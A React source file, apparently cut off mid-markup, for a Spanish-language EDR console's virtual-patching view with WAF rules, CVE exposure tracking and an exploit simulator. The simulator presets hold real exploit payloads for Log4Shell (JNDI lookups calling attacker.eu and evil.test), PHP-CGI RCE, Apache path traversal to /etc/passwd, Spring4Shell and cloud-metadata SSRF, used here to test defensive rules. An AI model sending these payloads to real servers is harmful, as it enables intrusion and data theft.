"use client";

import React, { useEffect, useState } from 'react';
import {
  ShieldCheck, ShieldAlert, Zap, RefreshCw, Plus, Trash2, Play,
  Lock, Globe, Cpu, AlertTriangle, CheckCircle2, Flame, Radar, Settings2
} from 'lucide-react';
import {
  autoShieldHostCVEs, createVPatchRule, deleteVPatchRule, fetchVPatchEvents,
  fetchVPatchExposure, fetchVPatchRules, fetchVPatchStatus, refreshKEVFeed,
  syncVPatchRules, testVPatchPayload, updateVPatchRule
} from '@/lib/api';
import type {
  Agent, VPatchEvent, VPatchExposureReport, VPatchStatus,
  VPatchTestResult, VirtualPatchRule
} from '@/lib/types';

type SubTab = 'shields' | 'exposure' | 'simulator' | 'events';

const EXPLOIT_PRESETS = [
  {
    label: 'Log4Shell (CVE-2021-44228)',
    rule_id: 'vp-cve-2021-44228-log4shell',
    method: 'GET',
    uri: '/api/login',
    query: '',
    headers: { 'User-Agent': '${jndi:ldap://attacker.eu/exploit}' },
    body: '',
  },
  {
    label: 'PHP-CGI RCE (CVE-2024-4577)',
    rule_id: 'vp-cve-2024-4577-php-cgi',
    method: 'POST',
    uri: '/index.php',
    query: '%ad-d+allow_url_include=1+-d+auto_prepend_file=php://input',
    headers: {},
    body: '<?php system("whoami"); ?>',
  },
  {
    label: 'Apache Path Traversal (CVE-2021-41773)',
    rule_id: 'vp-cve-2021-41773-apache-traversal',
    method: 'GET',
    uri: '/cgi-bin/.%252e/.%252e/.%252e/.%252e/etc/passwd',
    query: '',
    headers: {},
    body: '',
  },
  {
    label: 'Spring4Shell (CVE-2022-22965)',
    rule_id: 'vp-cve-2022-22965-spring4shell',
    method: 'POST',
    uri: '/app/submit',
    query: '',
    headers: {},
    body: 'class.module.classLoader.resources.context.parent.pipeline.first.pattern=shell',
  },
  {
    label: '0-Day SQLi / SSRF Cloud',
    rule_id: 'vp-owasp-sqli-cmdi-ssrf-0day',
    method: 'GET',
    uri: '/api/proxy',
    query: 'url=http://169.254.169.254/latest/meta-data/',
    headers: {},
    body: '',
  },
];

const EU_THREAT_MATRIX = [
  {
    name: 'Explotación acelerada de CVEs perimetrales',
    source: 'ENISA / CCN-CERT',
    detail: 'VPNs, firewalls, servidores web y servicios sin parchear (60% de los accesos iniciales).',
    mitigation: 'Proxy WAF L7 + Microsegmentación de puertos + Radar CISA KEV.',
  },
  {
    name: 'Ransomware y Doble Extorsión',
    source: 'FM CyberSecurity / INCIBE',
    detail: 'Cifrado masivo y exfiltración previa con rclone/megacmd hacia nubes externas.',
    mitigation: 'Regla edr-025 + Escudo lateral RDP/SMB + Anti-Ransomware Canarios/Entropía.',
  },
  {
    name: 'ClickFix / Fake CAPTCHA',
    source: 'ENISA Threat Landscape',
    detail: 'Ingeniería social que induce al usuario a ejecutar PowerShell/mshta desde Explorador.',
    mitigation: 'Regla edr-023 + Scorer clickfix_lure_execution + Contención automática.',
  },
  {
    name: 'Infostealers (robo de sesiones y contraseñas)',
    source: 'INCIBE / ENISA',
    detail: 'Extracción de Login Data/cookies de navegadores y credenciales cloud (.aws/FileZilla).',
    mitigation: 'Regla edr-024 + Secuencia seq-infostealer-exfil.',
  },
  {
    name: 'Campañas DDoS L7 Hacktivistas',
    source: 'FM CyberSecurity / España',
    detail: 'Inundaciones HTTP contra administraciones, banca, energía y transporte.',
    mitigation: 'Escudo Anti-DDoS L7 con rate limiting acotado por IP y bloqueo de escáneres.',
  },
];

export function VirtualPatchingView({
  agents,
  onNotify,
}: {
  agents: Agent[];
  onNotify?: (msg: string, type: 'success' | 'error' | 'warning' | 'info') => void;
}) {
  const [subTab, setSubTab] = useState<SubTab>('shields');
  const [status, setStatus] = useState<VPatchStatus | null>(null);
  const [rules, setRules] = useState<VirtualPatchRule[]>([]);
  const [events, setEvents] = useState<VPatchEvent[]>([]);
  const [exposure, setExposure] = useState<VPatchExposureReport | null>(null);
  const [loading, setLoading] = useState(false);

  const [editingRule, setEditingRule] = useState<VirtualPatchRule | null>(null);
  const [showCreate, setShowCreate] = useState(false);
  const [newName, setNewName] = useState('');
  const [newCVE, setNewCVE] = useState('');
  const [newCategory, setNewCategory] = useState<'http_waf' | 'network_port' | 'runtime_guard' | 'ddos_shield'>('http_waf');
  const [newSeverity, setNewSeverity] = useState<'critical' | 'high' | 'medium'>('critical');
  const [newListen, setNewListen] = useState('0.0.0.0:8088');
  const [newUpstream, setNewUpstream] = useState('http://127.0.0.1:8080');
  const [newPattern, setNewPattern] = useState('');
  const [newPort, setNewPort] = useState('8080');
  const [newCIDRs, setNewCIDRs] = useState('10.0.0.0/8,192.168.0.0/16');
  const [newParents, setNewParents] = useState('httpd.exe,nginx.exe');
  const [newChildren, setNewChildren] = useState('cmd.exe,powershell.exe,sh,bash');

  // Simulator state
  const [simRuleId, setSimRuleId] = useState('');
  const [simMethod, setSimMethod] = useState('GET');
  const [simURI, setSimURI] = useState('/api/login');
  const [simQuery, setSimQuery] = useState('');
  const [simUA, setSimUA] = useState('${jndi:ldap://evil.test/x}');
  const [simBody, setSimBody] = useState('');
  const [simResult, setSimResult] = useState<VPatchTestResult | null>(null);

  const loadAll = async () => {
    try {
      const [st, rs, evs, exp] = await Promise.all([
        fetchVPatchStatus(),
        fetchVPatchRules(),
        fetchVPatchEvents(100),
        fetchVPatchExposure(),
      ]);
      setStatus(st);
      setRules(Array.isArray(rs.rules) ? rs.rules : []);
      setEvents(Array.isArray(evs.events) ? evs.events : []);
      setExposure(exp);
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error cargando Escudo CVE', 'error');
    }
  };

  useEffect(() => {
    loadAll();
  }, []);

  const handleToggleRule = async (rule: VirtualPatchRule) => {
    setLoading(true);
    try {
      await updateVPatchRule(rule.id, { ...rule, enabled: !rule.enabled });
      onNotify?.(
        !rule.enabled ? `Escudo activado: ${rule.name}` : `Escudo desactivado: ${rule.name}`,
        'success'
      );
      await loadAll();
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error actualizando escudo', 'error');
    } finally {
      setLoading(false);
    }
  };

  const handleChangeMode = async (rule: VirtualPatchRule, mode: 'detect' | 'enforce') => {
    setLoading(true);
    try {
      await updateVPatchRule(rule.id, { ...rule, mode });
      onNotify?.(`Modo actualizado a ${mode === 'enforce' ? 'BLOQUEAR' : 'DETECTAR'}`, 'success');
      await loadAll();
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error cambiando modo', 'error');
    } finally {
      setLoading(false);
    }
  };

  const handleSaveEdit = async () => {
    if (!editingRule) return;
    setLoading(true);
    try {
      await updateVPatchRule(editingRule.id, editingRule as unknown as Record<string, unknown>);
      onNotify?.('Configuración del escudo guardada y sincronizada', 'success');
      setEditingRule(null);
      await loadAll();
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error guardando escudo', 'error');
    } finally {
      setLoading(false);
    }
  };

  const handleDeleteRule = async (rule: VirtualPatchRule) => {
    if (!confirm(`¿Eliminar escudo personalizado "${rule.name}"?`)) return;
    setLoading(true);
    try {
      await deleteVPatchRule(rule.id);
      onNotify?.('Escudo eliminado', 'success');
      await loadAll();
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error eliminando escudo', 'error');
    } finally {
      setLoading(false);
    }
  };

  const handleSyncAll = async () => {
    setLoading(true);
    try {
      const res = await syncVPatchRules();
      onNotify?.(`Escudos sincronizados con ${res.pushed_agents ?? 0} agente(s)`, 'success');
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error sincronizando', 'error');
    } finally {
      setLoading(false);
    }
  };

  const handleRefreshKEV = async () => {
    setLoading(true);
    try {
      const res = await refreshKEVFeed();
      onNotify?.(`Catálogo CISA KEV actualizado (${res.count} CVEs activos)`, 'success');
      await loadAll();
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error actualizando CISA KEV', 'error');
    } finally {
      setLoading(false);
    }
  };

  const handleApplyRecommended = async (ruleId: string) => {
    const rule = rules.find(r => r.id === ruleId);
    if (!rule) return;
    setLoading(true);
    try {
      await updateVPatchRule(rule.id, { ...rule, enabled: true, mode: 'enforce' });
      onNotify?.(`Blindaje aplicado: ${rule.name}`, 'success');
      await loadAll();
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error aplicando escudo', 'error');
    } finally {
      setLoading(false);
    }
  };

  const handleAutoShieldHost = async (hostId: string) => {
    setLoading(true);
    try {
      const res = await autoShieldHostCVEs(hostId, { mode: 'enforce' });
      onNotify?.(
        `Host ${hostId}: ${res.shielded_packages} paquete(s) blindados (${res.created_rules} regla(s) creadas, ${res.activated_builtins} integrada(s) activadas)`,
        'success'
      );
      await loadAll();
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error blindando host', 'error');
    } finally {
      setLoading(false);
    }
  };

  const handleCreateCustom = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!newName.trim()) return;
    setLoading(true);
    try {
      const cidrs = newCIDRs.split(',').map(s => s.trim()).filter(Boolean);
      const payload: Record<string, unknown> = {
        name: newName.trim(),
        cve_id: newCVE.trim() || '0-DAY-CUSTOM',
        severity: newSeverity,
        category: newCategory,
        enabled: true,
        mode: 'enforce',
        description: 'Escudo virtual personalizado creado desde consola Sentinel EDR.',
      };
      if (newCategory === 'http_waf' || newCategory === 'ddos_shield') {
        payload.http_shield = {
          listen_addr: newListen.trim(),
          upstream_addr: newUpstream.trim(),
          block_status_code: newCategory === 'ddos_shield' ? 429 : 403,
          rate_limit_per_min: newCategory === 'ddos_shield' ? 120 : 0,
          allowed_cidrs: cidrs,
          patterns: newPattern.trim()
            ? [{ id: 'custom-1', name: 'Patrón personalizado', target: 'any', match_type: 'regex', pattern: newPattern.trim(), case_insensitive: true }]
            : [],
        };
      } else if (newCategory === 'network_port') {
        payload.network_shield = {
          port: Number(newPort) || 8080,
          protocol: 'tcp',
          direction: 'in',
          action: 'restrict_to_cidrs',
          allowed_cidrs: cidrs,
        };
      } else {
        payload.runtime_guard = {
          parent_processes: newParents.split(',').map(s => s.trim()).filter(Boolean),
          forbidden_children: newChildren.split(',').map(s => s.trim()).filter(Boolean),
          auto_contain: true,
        };
      }
      await createVPatchRule(payload);
      setShowCreate(false);
      setNewName('');
      setNewCVE('');
      setNewPattern('');
      onNotify?.('Escudo virtual 0-Day creado y activado', 'success');
      await loadAll();
    } catch (err) {
      onNotify?.(err instanceof Error ? err.message : 'Error creando escudo', 'error');
    } finally {
      setLoading(false);
    }
  };

  const runSimulation = async (preset?: typeof EXPLOIT_PRESETS[number]) => {
    setLoading(true);
    try {
      const res = await testVPatchPayload(
        preset
          ? {
              rule_id: preset.rule_id,
              method: preset.method,
              uri: preset.uri,
              query: preset.query,
              headers: preset.headers,
              body: preset.body,
            }
          : {
              rule_id: simRuleId || undefined,
              method: simMethod,
              uri: simURI,
              query: simQuery,
              headers: simUA ? { 'User-Agent': simUA } : {},
              body: simBody,
            }
      );
      setSimResult(res);
    } catch (e) {
      onNotify?.(e instanceof Error ? e.message : 'Error ejecutando simulación', 'error');
    } finally {
      setLoading(false);
    }
  };

  const categoryBadge = (cat: string) => {
    switch (cat) {
      case 'http_waf': return { label: 'HTTP WAF', icon: Globe, cls: 'bg-sky-500/15 text-sky-300 border-sky-500/30' };
      case 'network_port': return { label: 'Firewall Puerto', icon: Lock, cls: 'bg-amber-500/15 text-amber-300 border-amber-500/30' };
      case 'runtime_guard': return { label: 'Guardia Runtime', icon: Cpu, cls: 'bg-purple-500/15 text-purple-300 border-purple-500/30' };
      case 'ddos_shield': return { label: 'Anti-DDoS L7', icon: Zap, cls: 'bg-rose-500/15 text-rose-300 border-rose-500/30' };
      default: return { label: cat, icon: ShieldCheck, cls: 'bg-slate-700 text-slate-300 border-slate-600' };
    }
  };

  const sevBadge = (sev: string) => {
    switch (sev) {
      case 'critical': return 'bg-red-500/20 text-red-300 border-red-500/40';
      case 'high': return 'bg-orange-500/20 text-orange-300 border-orange-500/40';
      case 'medium': return 'bg-yellow-500/20 text-yellow-300 border-yellow-500/40';
      default: return 'bg-slate-700 text-slate-300 border-slate-600';
    }
  };

  return (
    <div className="space-y-6">
      {/* Header */}
      <div className="flex flex-wrap items-center justify-between gap-4">
        <div>
          <h2 className="text-2xl font-bold text-white flex items-center gap-2">
            <ShieldCheck className="w-7 h-7 text-emerald-400" />
            Escudo Virtual / CVE Shield
          </h2>
          <p className="text-sm text-slate-400 mt-1">
            Capa externa de mitigación (WAF L7, Anti-DDoS, microsegmentación y guardia runtime) para blindar servicios sin actualizar o CVEs sin parchear por el fabricante.
          </p>
        </div>
        <div className="flex flex-wrap items-center gap-2">
          <button
            onClick={() => setShowCreate(v => !v)}
            className="px-3 py-2 rounded-lg bg-emerald-600 hover:bg-emerald-500 text-white text-sm font-medium flex items-center gap-1.5"
          >
            <Plus className="w-4 h-4" />
            Crear Escudo 0-Day
          </button>
          <button
            onClick={handleSyncAll}
            disabled={loading}
            className="px-3 py-2 rounded-lg bg-slate-800 hover:bg-slate-700 border border-slate-600 text-slate-100 text-sm flex items-center gap-1.5"
          >
            <RefreshCw className={`w-4 h-4 ${loading ? 'animate-spin' : ''}`} />
            Sincronizar ({agents.filter(a => a.streamConnected).length})
          </button>
        </div>
      </div>

      {/* KPI Cards */}
      <div className="grid grid-cols-1 md:grid-cols-4 gap-4">
        <div className="bg-slate-900 border border-slate-700 rounded-xl p-4">
          <div className="text-xs text-slate-400 uppercase tracking-wider">Escudos Activos</div>
          <div className="text-2xl font-bold text-emerald-400 mt-1">
            {status?.active_rules ?? 0} <span className="text-sm text-slate-500 font-normal">/ {status?.total_rules ?? rules.length}</span>
          </div>
          <div className="text-xs text-slate-500 mt-1">
            {status?.enforce_rules ?? 0} bloqueando · {status?.detect_rules ?? 0} detectando
          </div>
        </div>
        <div className="bg-slate-900 border border-slate-700 rounded-xl p-4">
          <div className="text-xs text-slate-400 uppercase tracking-wider">Ataques Bloqueados</div>
          <div className="text-2xl font-bold text-rose-400 mt-1">{status?.blocked_events ?? 0}</div>
          <div className="text-xs text-slate-500 mt-1">{status?.total_events ?? 0} eventos registrados</div>
        </div>
        <div className="bg-slate-900 border border-slate-700 rounded-xl p-4">
          <div className="text-xs text-slate-400 uppercase tracking-wider">Exposición CVE / Blindaje</div>
          <div className="text-2xl font-bold text-amber-400 mt-1">
            {exposure?.total_exposed ?? 0} <span className="text-sm text-slate-500 font-normal">expuestos</span>
          </div>
          <div className="text-xs text-slate-500 mt-1">
            {exposure?.total_shielded ?? 0} blindados ({(exposure?.coverage_percent ?? 0).toFixed(0)}% cobertura)
          </div>
        </div>
        <div className="bg-slate-900 border border-slate-700 rounded-xl p-4">
          <div className="text-xs text-slate-400 uppercase tracking-wider">Catálogo CISA KEV</div>
          <div className="text-2xl font-bold text-sky-400 mt-1">{status?.kev_count ?? exposure?.kev_count ?? 0}</div>
          <div className="text-xs text-slate-500 mt-1">
            {exposure?.kev_matches ?? 0} coincidencias en flota
          </div>
        </div>
      </div>

      {/* Create Custom 0-Day Shield Form */}
      {showCreate && (
        <form onSubmit={handleCreateCustom} className="bg-slate-900 border border-emerald-600/50 rounded-xl p-5 space-y-4">
          <div className="flex items-center justify-between">
            <h3 className="text-base font-semibold text-white">Nuevo Escudo Virtual 0-Day / CVE sin parchear</h3>
            <button type="button" onClick={() => setShowCreate(false)} className="text-xs text-slate-400 hover:text-white">Cerrar</button>
          </div>
          <div className="grid grid-cols-1 md:grid-cols-4 gap-3">
            <input value={newName} onChange={e => setNewName(e.target.value)} required placeholder="Nombre del escudo" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
            <input value={newCVE} onChange={e => setNewCVE(e.target.value)} placeholder="CVE-2026-XXXXX (opcional)" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
            <select value={newCategory} onChange={e => setNewCategory(e.target.value as typeof newCategory)} className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white">
              <option value="http_waf">HTTP WAF (Proxy Inverso)</option>
              <option value="ddos_shield">Anti-DDoS L7 (Rate Limit)</option>
              <option value="network_port">Firewall Puerto (CIDR)</option>
              <option value="runtime_guard">Guardia Runtime (Proceso)</option>
            </select>
            <select value={newSeverity} onChange={e => setNewSeverity(e.target.value as typeof newSeverity)} className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white">
              <option value="critical">Crítica</option>
              <option value="high">Alta</option>
              <option value="medium">Media</option>
            </select>
          </div>
          {(newCategory === 'http_waf' || newCategory === 'ddos_shield') && (
            <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
              <input value={newListen} onChange={e => setNewListen(e.target.value)} placeholder="Escucha (ej. 0.0.0.0:8088)" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
              <input value={newUpstream} onChange={e => setNewUpstream(e.target.value)} placeholder="Servicio real (http://127.0.0.1:8080)" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
              <input value={newPattern} onChange={e => setNewPattern(e.target.value)} placeholder="Regex exploit (ej. /debug/exec|jndi:)" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
            </div>
          )}
          {newCategory === 'network_port' && (
            <div className="grid grid-cols-1 md:grid-cols-2 gap-3">
              <input value={newPort} onChange={e => setNewPort(e.target.value)} placeholder="Puerto TCP a proteger (ej. 3389)" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
              <input value={newCIDRs} onChange={e => setNewCIDRs(e.target.value)} placeholder="CIDRs permitidos (separados por coma)" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
            </div>
          )}
          {newCategory === 'runtime_guard' && (
            <div className="grid grid-cols-1 md:grid-cols-2 gap-3">
              <input value={newParents} onChange={e => setNewParents(e.target.value)} placeholder="Procesos protegidos (httpd.exe,nginx.exe)" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
              <input value={newChildren} onChange={e => setNewChildren(e.target.value)} placeholder="Hijos prohibidos (cmd.exe,powershell.exe)" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
            </div>
          )}
          <div className="flex justify-end">
            <button type="submit" disabled={loading} className="px-4 py-2 rounded-lg bg-emerald-600 hover:bg-emerald-500 text-white text-sm font-medium">
              Activar Escudo 0-Day
            </button>
          </div>
        </form>
      )}

      {/* Sub-tabs */}
      <div className="flex flex-wrap gap-2 border-b border-slate-700 pb-2">
        {[
          { id: 'shields', label: 'Escudos Virtuales', icon: ShieldCheck },
          { id: 'exposure', label: 'Radar CVE y Exposición (CISA KEV)', icon: Radar },
          { id: 'simulator', label: 'Simulador de Exploits', icon: Play },
          { id: 'events', label: 'Bloqueos y Amenazas Europa/España', icon: Flame },
        ].map(tab => (
          <button
            key={tab.id}
            onClick={() => setSubTab(tab.id as SubTab)}
            className={`px-3 py-2 rounded-lg text-sm font-medium flex items-center gap-2 transition-colors ${
              subTab === tab.id ? 'bg-emerald-600 text-white' : 'text-slate-400 hover:bg-slate-800 hover:text-white'
            }`}
          >
            <tab.icon className="w-4 h-4" />
            {tab.label}
          </button>
        ))}
      </div>

      {/* Sub-tab 1: Shields */}
      {subTab === 'shields' && (
        <div className="space-y-3">
          {rules.map(rule => {
            const badge = categoryBadge(rule.category);
            const BadgeIcon = badge.icon;
            return (
              <div key={rule.id} className={`bg-slate-900 border rounded-xl p-4 ${rule.enabled ? 'border-emerald-600/60' : 'border-slate-700'}`}>
                <div className="flex flex-wrap items-start justify-between gap-3">
                  <div className="space-y-1 flex-1 min-w-[260px]">
                    <div className="flex flex-wrap items-center gap-2">
                      <span className="font-semibold text-white">{rule.name}</span>
                      {rule.cve_id && (
                        <span className="px-2 py-0.5 text-xs font-mono rounded border bg-slate-800 text-emerald-300 border-slate-600">
                          {rule.cve_id}
                        </span>
                      )}
                      <span className={`px-2 py-0.5 text-xs rounded border flex items-center gap-1 ${badge.cls}`}>
                        <BadgeIcon className="w-3 h-3" /> {badge.label}
                      </span>
                      <span className={`px-2 py-0.5 text-xs uppercase rounded border ${sevBadge(rule.severity)}`}>
                        {rule.severity}
                      </span>
                    </div>
                    <p className="text-xs text-slate-400">{rule.description}</p>
                    {rule.target_products && rule.target_products.length > 0 && (
                      <div className="text-[11px] text-slate-500">
                        Servicios objetivo: {rule.target_products.join(', ')}
                      </div>
                    )}
                  </div>
                  <div className="flex flex-wrap items-center gap-2">
                    <select
                      value={rule.mode}
                      onChange={e => handleChangeMode(rule, e.target.value as 'detect' | 'enforce')}
                      className="bg-slate-800 border border-slate-600 rounded-lg px-2 py-1.5 text-xs text-white"
                    >
                      <option value="detect">Solo Detectar</option>
                      <option value="enforce">Bloquear (Enforce)</option>
                    </select>
                    <button
                      onClick={() => setEditingRule(rule)}
                      className="p-2 rounded-lg bg-slate-800 hover:bg-slate-700 text-slate-300"
                      title="Configurar parámetros"
                    >
                      <Settings2 className="w-4 h-4" />
                    </button>
                    <button
                      onClick={() => handleToggleRule(rule)}
                      className={`px-3 py-1.5 rounded-lg text-xs font-medium ${
                        rule.enabled
                          ? 'bg-emerald-600 hover:bg-emerald-500 text-white'
                          : 'bg-slate-700 hover:bg-slate-600 text-slate-200'
                      }`}
                    >
                      {rule.enabled ? 'Activo' : 'Activar'}
                    </button>
                    {!rule.built_in && (
                      <button
                        onClick={() => handleDeleteRule(rule)}
                        className="p-2 rounded-lg bg-red-900/30 hover:bg-red-900/60 text-red-400"
                        title="Eliminar escudo personalizado"
                      >
                        <Trash2 className="w-4 h-4" />
                      </button>
                    )}
                  </div>
                </div>
              </div>
            );
          })}

          {editingRule && (
            <div className="fixed inset-0 bg-black/70 z-50 flex items-center justify-center p-4">
              <div className="bg-slate-900 border border-slate-600 rounded-xl p-5 max-w-lg w-full space-y-4">
                <h3 className="text-lg font-bold text-white">Configurar {editingRule.name}</h3>
                {editingRule.http_shield && (
                  <div className="space-y-2">
                    <label className="block text-xs text-slate-400">Dirección de escucha del proxy (ej. 0.0.0.0:8088)</label>
                    <input
                      value={editingRule.http_shield.listen_addr || ''}
                      onChange={e => setEditingRule({ ...editingRule, http_shield: { ...editingRule.http_shield!, listen_addr: e.target.value } })}
                      className="w-full bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white"
                    />
                    <label className="block text-xs text-slate-400">Servicio real destino / Upstream (ej. http://127.0.0.1:8080)</label>
                    <input
                      value={editingRule.http_shield.upstream_addr || ''}
                      onChange={e => setEditingRule({ ...editingRule, http_shield: { ...editingRule.http_shield!, upstream_addr: e.target.value } })}
                      className="w-full bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white"
                    />
                    <label className="block text-xs text-slate-400">Límite de peticiones / min por IP (Anti-DDoS, 0 = sin límite)</label>
                    <input
                      type="number"
                      value={editingRule.http_shield.rate_limit_per_min ?? 0}
                      onChange={e => setEditingRule({ ...editingRule, http_shield: { ...editingRule.http_shield!, rate_limit_per_min: Number(e.target.value) } })}
                      className="w-full bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white"
                    />
                  </div>
                )}
                {editingRule.network_shield && (
                  <div className="space-y-2">
                    <label className="block text-xs text-slate-400">CIDRs permitidos (separados por coma)</label>
                    <input
                      value={(editingRule.network_shield.allowed_cidrs || []).join(', ')}
                      onChange={e => setEditingRule({
                        ...editingRule,
                        network_shield: {
                          ...editingRule.network_shield!,
                          allowed_cidrs: e.target.value.split(',').map(s => s.trim()).filter(Boolean),
                        },
                      })}
                      className="w-full bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white"
                    />
                  </div>
                )}
                <div className="space-y-2">
                  <label className="block text-xs text-slate-400">Hosts objetivo (IDs separados por coma; vacío = toda la flota)</label>
                  <input
                    value={(editingRule.target_hosts || []).join(', ')}
                    onChange={e => setEditingRule({
                      ...editingRule,
                      target_hosts: e.target.value.split(',').map(s => s.trim()).filter(Boolean),
                    })}
                    className="w-full bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white"
                  />
                </div>
                <div className="flex justify-end gap-2">
                  <button onClick={() => setEditingRule(null)} className="px-3 py-2 rounded-lg bg-slate-800 text-slate-300 text-sm">Cancelar</button>
                  <button onClick={handleSaveEdit} disabled={loading} className="px-4 py-2 rounded-lg bg-emerald-600 hover:bg-emerald-500 text-white text-sm font-medium">
                    Guardar y sincronizar
                  </button>
                </div>
              </div>
            </div>
          )}
        </div>
      )}

      {/* Sub-tab 2: Exposure Radar */}
      {subTab === 'exposure' && (
        <div className="space-y-4">
          <div className="flex items-center justify-between">
            <p className="text-sm text-slate-400">
              Cruce automático del inventario de software de la flota y alertas OSV frente al catálogo CISA KEV de CVEs explotados activamente.
            </p>
            <button
              onClick={handleRefreshKEV}
              disabled={loading}
              className="px-3 py-2 rounded-lg bg-sky-600 hover:bg-sky-500 text-white text-sm flex items-center gap-1.5"
            >
              <RefreshCw className={`w-4 h-4 ${loading ? 'animate-spin' : ''}`} />
              Actualizar CISA KEV
            </button>
          </div>
          {!exposure || exposure.items.length === 0 ? (
            <div className="bg-slate-900 border border-slate-700 rounded-xl p-8 text-center text-slate-400">
              <CheckCircle2 className="w-10 h-10 text-emerald-500 mx-auto mb-2" />
              Sin exposiciones detectadas todavía. Ejecuta un inventario de software en tus agentes para correlacionar CVEs y servicios.
            </div>
          ) : (
            <div className="overflow-x-auto bg-slate-900 border border-slate-700 rounded-xl">
              <table className="w-full text-sm">
                <thead className="bg-slate-800/70 text-slate-300 text-xs uppercase">
                  <tr>
                    <th className="p-3 text-left">Host</th>
                    <th className="p-3 text-left">Servicio / Paquete</th>
                    <th className="p-3 text-left">CVE / Origen</th>
                    <th className="p-3 text-left">Estado</th>
                    <th className="p-3 text-right">Acción</th>
                  </tr>
                </thead>
                <tbody className="divide-y divide-slate-800">
                  {exposure.items.map((it, idx) => (
                    <tr key={`${it.host_id}-${it.package_name}-${idx}`} className="hover:bg-slate-800/40">
                      <td className="p-3 font-mono text-xs text-slate-200">{it.hostname || it.host_id}</td>
                      <td className="p-3 text-white">{it.package_name} <span className="text-slate-500 text-xs">{it.package_version}</span></td>
                      <td className="p-3">
                        <span className="font-mono text-xs text-emerald-300">{it.cve_id || '-'}</span>
                        {it.ransomware_linked && (
                          <span className="ml-2 px-1.5 py-0.5 text-[10px] rounded bg-red-500/20 text-red-300 border border-red-500/40">RANSOMWARE</span>
                        )}
                      </td>
                      <td className="p-3">
                        {it.status === 'shielded' ? (
                          <span className="px-2 py-0.5 text-xs rounded bg-emerald-500/20 text-emerald-300 border border-emerald-500/40">BLINDADO</span>
                        ) : it.status === 'detect_only' ? (
                          <span className="px-2 py-0.5 text-xs rounded bg-amber-500/20 text-amber-300 border border-amber-500/40">SOLO DETECTAR</span>
                        ) : (
                          <span className="px-2 py-0.5 text-xs rounded bg-red-500/20 text-red-300 border border-red-500/40">EXPUESTO</span>
                        )}
                      </td>
                      <td className="p-3 text-right space-x-1.5 whitespace-nowrap">
                        {it.status !== 'shielded' && it.recommended_rule_id && (
                          <button
                            onClick={() => handleApplyRecommended(it.recommended_rule_id!)}
                            className="px-2.5 py-1 rounded bg-emerald-600 hover:bg-emerald-500 text-white text-xs font-medium"
                          >
                            Aplicar Escudo
                          </button>
                        )}
                        {it.status !== 'shielded' && !it.recommended_rule_id && (
                          <button
                            onClick={() => handleAutoShieldHost(it.host_id)}
                            disabled={loading}
                            className="px-2.5 py-1 rounded bg-emerald-600 hover:bg-emerald-500 text-white text-xs font-medium"
                          >
                            Blindar Host
                          </button>
                        )}
                      </td>
                    </tr>
                  ))}
                </tbody>
              </table>
            </div>
          )}
        </div>
      )}

      {/* Sub-tab 3: Exploit Simulator */}
      {subTab === 'simulator' && (
        <div className="space-y-4">
          <div className="bg-slate-900 border border-slate-700 rounded-xl p-4 space-y-3">
            <h3 className="text-sm font-semibold text-white">Pruebas rápidas de exploits reales (1 clic)</h3>
            <div className="flex flex-wrap gap-2">
              {EXPLOIT_PRESETS.map(p => (
                <button
                  key={p.label}
                  onClick={() => runSimulation(p)}
                  className="px-3 py-1.5 rounded-lg bg-slate-800 hover:bg-slate-700 border border-slate-600 text-xs text-emerald-300 flex items-center gap-1.5"
                >
                  <Play className="w-3 h-3" /> {p.label}
                </button>
              ))}
            </div>
          </div>

          <div className="bg-slate-900 border border-slate-700 rounded-xl p-4 space-y-3">
            <h3 className="text-sm font-semibold text-white">Prueba personalizada de payload HTTP</h3>
            <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
              <select value={simRuleId} onChange={e => setSimRuleId(e.target.value)} className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white">
                <option value="">Evaluar contra TODOS los escudos HTTP</option>
                {rules.filter(r => r.http_shield).map(r => (
                  <option key={r.id} value={r.id}>{r.name}</option>
                ))}
              </select>
              <select value={simMethod} onChange={e => setSimMethod(e.target.value)} className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white">
                <option value="GET">GET</option>
                <option value="POST">POST</option>
                <option value="PUT">PUT</option>
              </select>
              <input value={simURI} onChange={e => setSimURI(e.target.value)} placeholder="URI (/api/login)" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
            </div>
            <div className="grid grid-cols-1 md:grid-cols-2 gap-3">
              <input value={simQuery} onChange={e => setSimQuery(e.target.value)} placeholder="Query string" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
              <input value={simUA} onChange={e => setSimUA(e.target.value)} placeholder="Header User-Agent" className="bg-slate-800 border border-slate-600 rounded-lg px-3 py-2 text-sm text-white" />
            </div>
